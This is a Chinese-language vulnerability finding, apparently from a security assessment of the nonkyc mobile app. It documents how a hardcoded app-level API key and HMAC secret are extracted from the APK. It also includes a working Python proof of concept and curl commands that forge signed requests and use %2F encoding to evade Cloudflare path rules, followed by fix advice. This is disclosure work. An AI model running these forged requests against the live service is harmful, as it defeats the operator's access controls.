# nonkyc 移动 App 硬编码 App 级 API Key + HMAC secret → 伪造签名绕过 App 身份门禁与 CF WAF 路径规则

（本条为 finding 461 与 finding 483 的合并条目：同一根因、同一利用链，483 补充了
"仅伪造 X-App-Agent 无效"的否定对照、request-reset 端点基线、api.nonkyc.io 等价性与
Turnstile 影响边界。凭据一律以占位符表示，复现时从目标 APK 现取。）

## 1. 一句话

Android App（React Native / Hermes，`ext/assets/index.android.bundle`）把 **App 级
X-API-KEY** 与 **HMAC-SHA256 secret** 硬编码在 Register/Login 模块的 closure 里。
任何人下载公开 APK 离线解析即可得到，用它们给 `api/v2/mobile/*` 请求签名，服务端就会
把它当作"来自官方 App"的身份；配合 `%2F` 路径编码还能绕过 Cloudflare 对 `/mobile/*`
的路径规则。

**影响边界**：App 级静态凭据 ≠ 用户会话。用户密码、Turnstile、用户级 `X-Access-Token`
仍全部生效，未取得账户接管。真实危害是：App-only 门禁与 CF 路径规则完全失效，
全部移动端业务 API 暴露给任意非 App 客户端（可做接口面测绘、前端保护绕过的验证前置），
且密钥只能靠 App 发版轮换。

## 2. 静态提取（离线，无需账号）

```bash
# 2.1 取 APK，确认 bundle 是 Hermes
curl -sSLO https://downloads.nonkyc.io/NonKyc.apk
unzip -o NonKyc.apk 'assets/index.android.bundle' -d apk/ 2>/dev/null \
  || unzip -o NonKyc.apk 'ext/assets/index.android.bundle' -d apk/
xxd -l 4 apk/*/index.android.bundle     # 期望 c6 1f bc 03

# 2.2 解析 Hermes 字节码
pip install hermes-dec
python - <<'PY'
from hermes_dec.parsers.hbc_parser import HBCParser
from hermes_dec.disassembly.disassembler import disassemble
# 具体 API 以所装版本为准；目标是拿到函数体里的 const-string 与 closure slot 赋值
PY

# 2.3 定位：Register/Login 模块的 closure
#   fn_13268.js:24  slot2 = <APP_KEY>      (X-API-KEY)
#   fn_13268.js:26  slot3 = <APP_SECRET>   (HMAC 密钥)
#   fn_14206.js     签名实现：
#       HmacSHA256(key = slot3, data = apiKey + url + body + nonce)
```

两个常量在所有安装包/所有用户间相同，属于站点级 App 身份，不是用户凭据；
入库时以 `<APP_KEY>` / `<APP_SECRET>` 占位，复现时从目标 APK 现取。

## 3. 签名算法

```
msg    = APP_KEY + FULL_URL + RAW_BODY + NONCE
sign   = hex( HMAC_SHA256(key=APP_SECRET, msg=msg) )
nonce  = "<epoch_millis>-<8 hex chars>"
headers:
  X-API-KEY   : APP_KEY
  X-API-NONCE : nonce
  X-API-SIGN  : sign
```

要点：
- `FULL_URL` 用**规范化**（未编码）URL，如 `https://mobileapi.nonkyc.io/api/v2/mobile/user/2fa/request-reset`。
- `RAW_BODY` 必须是实际发送的原始字符串（紧凑 JSON，不要重排/美化）。
- nonce 一次性，服务端消费后重放返回 `Bad Nonce`。

## 4. 最小复现脚本

```python
#!/usr/bin/env python3
# usage: python3 poc.py
import hmac, hashlib, time, os, json, urllib.request, urllib.error, ssl

BASE    = "https://mobileapi.nonkyc.io"   # api.nonkyc.io 等价（同一后端）
APP_KEY = "<APP_KEY>"     # APK: fn_13268.js:24 (closure slot2)
SECRET  = "<APP_SECRET>"  # APK: fn_13268.js:26 (closure slot3)

def nonce():
    return f"{int(time.time()*1000)}-{os.urandom(4).hex()}"

def sign(canonical_path, body, n):
    msg = APP_KEY + BASE + canonical_path + body + n
    return hmac.new(SECRET.encode(), msg.encode("utf-8"), hashlib.sha256).hexdigest()

def call(wire_path, canonical_path, body, extra=None):
    """wire_path 故意用 %2F，canonical_path 用于签名"""
    n = nonce()
    req = urllib.request.Request(BASE + wire_path, data=body.encode(), method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("X-API-KEY",   APP_KEY)
    req.add_header("X-API-NONCE", n)
    req.add_header("X-API-SIGN",  sign(canonical_path, body, n))
    for k, v in (extra or {}).items():
        req.add_header(k, v)
    ctx = ssl.create_default_context()
    try:
        r = urllib.request.urlopen(req, context=ctx, timeout=20)
        return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")

if __name__ == "__main__":
    body = json.dumps({"email": "zz_probe@example.invalid", "password": "Xk9$mQ2#vL7!pZ4"})
    print(call("/api/v2/mobile%2Fuser%2F2fa%2Frequest-reset",
               "/api/v2/mobile/user/2fa/request-reset", body))
    # 否定对照：只伪造客户端标识头，应仍被中间件拦
    print(call("/api/v2/mobile%2Fuser%2F2fa%2Frequest-reset",
               "/api/v2/mobile/user/2fa/request-reset", body,
               {"X-App-Agent": "NonKycPWA/v1.3.46"}))
```

curl 等价（签名值需先算好）：

```bash
curl -sS -D - 'https://mobileapi.nonkyc.io/api/v2/mobile%2Fuser%2F2fa%2Frequest-reset' \
  -H 'Content-Type: application/json' \
  -H 'X-API-KEY: <APP_KEY>' \
  -H 'X-API-NONCE: <ms>-<8hex>' \
  -H 'X-API-SIGN: <hex hmac>' \
  --data-raw '{"email":"zz_probe@example.invalid","password":"WrongPass123!"}'
```

## 5. 判据（三态，缺一不可）

| 状态 | 请求 | 期望响应 | 说明 |
|---|---|---|---|
| A 无签名 | POST `/api/v2/mobile%2Fuser%2F2fa%2Frequest-reset`，不带三头 | `401` `text/plain` `Not Authorized` | 被签名中间件拦在业务层之前 |
| A' 仅伪造头 | 同上 + `X-App-Agent: NonKycPWA/v1.3.46`（或浏览器 UA） | 仍 `401` `text/plain` `Not Authorized` | **否定对照**：客户端标识头不是门禁，门禁是签名 |
| B 有效签名 | 同路径，三头齐备 | `401 application/json; charset=utf-8` `{"error":{"code":1002,"message":"Not Authorized","description":"Invalid Login credentials"}}` | 已进入业务层口令比对（关键证据） |
| C 影响边界 | 有效签名 + 无 `X-Access-Token` GET `/api/v2/mobile/user/info` | `401 {"error":{"code":401,...}}` | 静态 Key 不等于用户会话 |
| D 验证码仍在 | 有效签名 POST `/api/v2/mobile%2Femailpinforgotpass` | `400 {"error":{"code":10000,"message":"Captcha verification failed"}}` | Turnstile 在业务层，无法免验证码发信 |

判定核心：响应 `Content-Type` 从 `text/plain` 变为 `application/json` 并出现业务错误码
（1002 / 1003 / 10000 / 200），即说明客户端身份门禁已被绕过。
不同端点/中间件阶段的无签名纯文本措辞可能是 `Not Authorized` 也可能是
`Nonce expired or invalid`，都属"被中间件拦"，不影响判据。

补充观察：
- `/api/v2/mobile/register` 有效签名 → `400 {"error":{"code":1007,"message":"Invalid request"}}`（仍需 emailpin/Turnstile 流程，未能自助注册）。
- nonce 重放 → `Bad Nonce`；连续错误登录第 6 次起 → `429` `code 1029`。
- `/mobile/login` 未编码路径会被 Cloudflare 拦截页拦（`Request blocked`），`%2F` 编码后直达业务层。
- `api.nonkyc.io` 与 `mobileapi.nonkyc.io` 同路径同对照结果一致（同一后端，换域名不解决问题）。

## 6. 失败/误判常见原因

| 现象 | 原因 |
|---|---|
| 一直 `401` 纯文本 | 签名串拼错：必须是 key + 完整 URL(含 https://) + 原始 body + nonce，无分隔符 |
| 一直 `401` 纯文本且头都对 | body 被重排：用 `data=` / `--data-raw` 传原串，`requests` 的 `json=` 会改空白 |
| 签名对但不过 | 签名用了 `%2F` 编码后的 URL；签名必须用规范化未编码 URL，请求行才用 `%2F` |
| 403 `Request blocked` | 用了未编码的 `/mobile/xxx`；改成 `%2F` 且只编码一次（curl 可能二次编码） |
| `Bad Nonce` | nonce 复用或格式不对（应为 `<毫秒>-<8hex>`） |
| 以为能直接读用户数据 | 私有端点还要 `X-Access-Token`；本漏洞只解决 App 身份层 |
| 以为能免验证码重置密码 | 密码重置/发信仍校验 Turnstile（code 10000） |
| 静态解析找不到常量 | bundle 可能不是 Hermes，或字符串被拆分/编码；先看魔数，再按 `HmacSHA256` / `X-API-KEY` 交叉定位 |

## 7. 修复建议

- App 级密钥不应作为唯一信任根；对移动端做 attestation（Play Integrity / App Attest）或按设备下发短期凭据。
- 服务端把 `%2F`、`//`、大小写等路径变体统一归一化后再做 WAF 规则匹配。
- 登录/发信接口在 App 身份之外仍需 Turnstile / 设备指纹，不要以路径规则作为唯一验证码开关。
- 密钥轮换要有服务端灰度能力，不能只靠发版。